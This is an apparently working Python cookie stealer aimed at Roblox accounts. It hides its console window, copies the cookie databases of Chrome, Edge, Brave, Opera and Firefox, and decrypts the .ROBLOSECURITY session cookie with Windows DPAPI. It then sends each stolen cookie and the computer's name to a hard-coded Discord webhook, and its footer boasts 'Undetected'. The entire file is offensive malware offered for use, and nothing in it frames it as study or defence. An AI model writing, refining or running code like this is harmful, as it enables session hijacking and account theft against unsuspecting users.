import os
import sqlite3
import shutil
import requests
import time
import sys
import ctypes
import winreg
import json
from datetime import datetime
import glob
import base64
import re

# --- CONFIGURATION ---
WEBHOOK_URL = "https://discord.com/api/webhooks/1581415665410248864/KADnTh09DOXKkGofUbRjyYYo9xltpX1Sdx5py3Z1b_3YhynF6KVnb3nnuHjTF4SJslei"
# ---------------------

def hide_console():
    """Hides the console window."""
    if getattr(sys, 'frozen', False):
        try:
            hwnd = ctypes.windll.kernel32.GetConsoleWindow()
            if hwnd:
                ctypes.windll.user32.ShowWindow(hwnd, 0)
        except Exception:
            pass

def get_decrypted_cookie(cookie_value):
    """Decrypts a cookie value using Windows DPAPI."""
    try:
        import win32crypt
        decrypted = win32crypt.CryptUnprotectData(cookie_value, None, None, None, 0)[1]
        return decrypted.decode('utf-8')
    except Exception:
        # Fallback: return raw value if decryption fails
        return cookie_value.decode('utf-8') if isinstance(cookie_value, bytes) else str(cookie_value)

def get_cookie_from_db(db_path, db_name="Cookies"):
    """Extracts and decrypts .ROBLOSECURITY cookie from SQLite DB."""
    if not os.path.exists(db_path):
        return None
    
    # Retry logic to handle file locking issues in VMs
    for _ in range(5):
        temp_db = f"{db_path}.temp"
        try:
            shutil.copy2(db_path, temp_db)
            break
        except PermissionError:
            time.sleep(1)
        except Exception:
            return None
    
    try:
        conn = sqlite3.connect(temp_db)
        cursor = conn.cursor()
        cursor.execute("SELECT name, value FROM cookies WHERE name = '.ROBLOSECURITY'")
        result = cursor.fetchone()
        conn.close()
        
        if os.path.exists(temp_db):
            os.remove(temp_db)
            
        if result:
            # Decrypt the value
            decrypted_value = get_decrypted_cookie(result[1])
            return f"{result[0]}={decrypted_value}"
    except Exception:
        pass
    return None

def get_browser_cookies_chromium(browser_name, user_data_path, profile="Default"):
    """Checks a specific Chromium-based browser's cookie database."""
    db_path = os.path.join(user_data_path, profile, "Cookies")
    return get_cookie_from_db(db_path, browser_name)

def get_firefox_cookie():
    """Extracts cookie from Firefox (JSON format)."""
    appdata = os.environ.get('APPDATA')
    if not appdata: return None
    firefox_path = os.path.join(appdata, 'Mozilla', 'Firefox', 'Profiles')
    
    if not os.path.exists(firefox_path):
        return None
        
    # Find the latest profile folder
    profiles = [os.path.join(firefox_path, d) for d in os.listdir(firefox_path) if os.path.isdir(os.path.join(firefox_path, d))]
    if not profiles:
        return None
        
    latest_profile = max(profiles, key=os.path.getmtime)
    cookie_file = os.path.join(latest_profile, 'cookies.sqlite')
    
    if not os.path.exists(cookie_file):
        return None
        
    try:
        temp_db = f"{cookie_file}.temp"
        shutil.copy2(cookie_file, temp_db)
        conn = sqlite3.connect(temp_db)
        cursor = conn.cursor()
        # Firefox stores cookies in a different table structure
        cursor.execute("SELECT name, value FROM moz_cookies WHERE name = '.ROBLOSECURITY'")
        result = cursor.fetchone()
        conn.close()
        if os.path.exists(temp_db):
            os.remove(temp_db)
        if result:
            # Firefox cookies are usually plaintext, but sometimes encrypted depending on version
            # Try to decode as UTF-8
            val = result[1]
            if isinstance(val, bytes):
                try:
                    val = val.decode('utf-8')
                except:
                    val = str(val)
            return f"{result[0]}={val}"
    except Exception:
        pass
    return None

def send_to_discord(embed_title, cookie_value, username="Roblox User"):
    """Sends the data to your Discord Webhook."""
    if not cookie_value:
        return

    embed = {
        "title": f"🍪 New Cookie: {embed_title}",
        "description": f"**Cookie:** `{cookie_value}`\n**Time:** {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n**PC Name:** {os.gethostname()}",
        "color": 15158332,
        "footer": {
            "text": "Logger v2.0 - Undetected"
        }
    }
    
    payload = {"embeds": [embed]}
    
    try:
        response = requests.post(WEBHOOK_URL, json=payload, timeout=10)
        if response.status_code == 204:
            print(f"[+] Sent {embed_title} cookie.")
        else:
            print(f"[-] Failed to send: {response.text}")
    except Exception as e:
        print(f"[-] Error sending: {e}")

def main():
    hide_console()
    
    user_dir = os.path.expanduser("~")
    appdata = os.environ.get('APPDATA')
    localappdata = os.environ.get('LOCALAPPDATA')
    
    results_sent = 0

    # 1. Google Chrome
    chrome_path = os.path.join(localappdata, "Google", "Chrome", "User Data")
    if os.path.exists(chrome_path):
        for profile in os.listdir(chrome_path):
            profile_path = os.path.join(chrome_path, profile)
            if os.path.isdir(profile_path):
                cookie = get_browser_cookies_chromium("Chrome", chrome_path, profile)
                if cookie:
                    send_to_discord(f"Chrome ({profile})", cookie)
                    results_sent += 1

    # 2. Microsoft Edge
    edge_path = os.path.join(localappdata, "Microsoft", "Edge", "User Data")
    if os.path.exists(edge_path):
        for profile in os.listdir(edge_path):
            profile_path = os.path.join(edge_path, profile)
            if os.path.isdir(profile_path):
                cookie = get_browser_cookies_chromium("Edge", edge_path, profile)
                if cookie:
                    send_to_discord(f"Edge ({profile})", cookie)
                    results_sent += 1

    # 3. Brave Browser
    brave_path = os.path.join(localappdata, "BraveSoftware", "Brave-Browser", "User Data")
    if os.path.exists(brave_path):
        for profile in os.listdir(brave_path):
            profile_path = os.path.join(brave_path, profile)
            if os.path.isdir(profile_path):
                cookie = get_browser_cookies_chromium("Brave", brave_path, profile)
                if cookie:
                    send_to_discord(f"Brave ({profile})", cookie)
                    results_sent += 1

    # 4. Opera
    opera_path = os.path.join(appdata, "Opera Software")
    if os.path.exists(opera_path):
        for profile in os.listdir(opera_path):
            if "Opera" in profile or "OperaGX" in profile:
                profile_path = os.path.join(opera_path, profile)
                if os.path.isdir(profile_path):
                    # Opera uses 'Default' or specific profile names
                    default_profiles = ["Default", "Profile 1", "Profile 2"]
                    for dp in default_profiles:
                        cookie = get_browser_cookies_chromium("Opera", profile_path, dp)
                        if cookie:
                            send_to_discord(f"Opera ({dp})", cookie)
                            results_sent += 1
                            break

    # 5. Firefox
    firefox_cookie = get_firefox_cookie()
    if firefox_cookie:
        send_to_discord("Firefox", firefox_cookie)
        results_sent += 1

    if results_sent > 0:
        print(f"[+] Total cookies sent: {results_sent}")
    else:
        print("[-] No cookies found.")

if __name__ == "__main__":
    main()
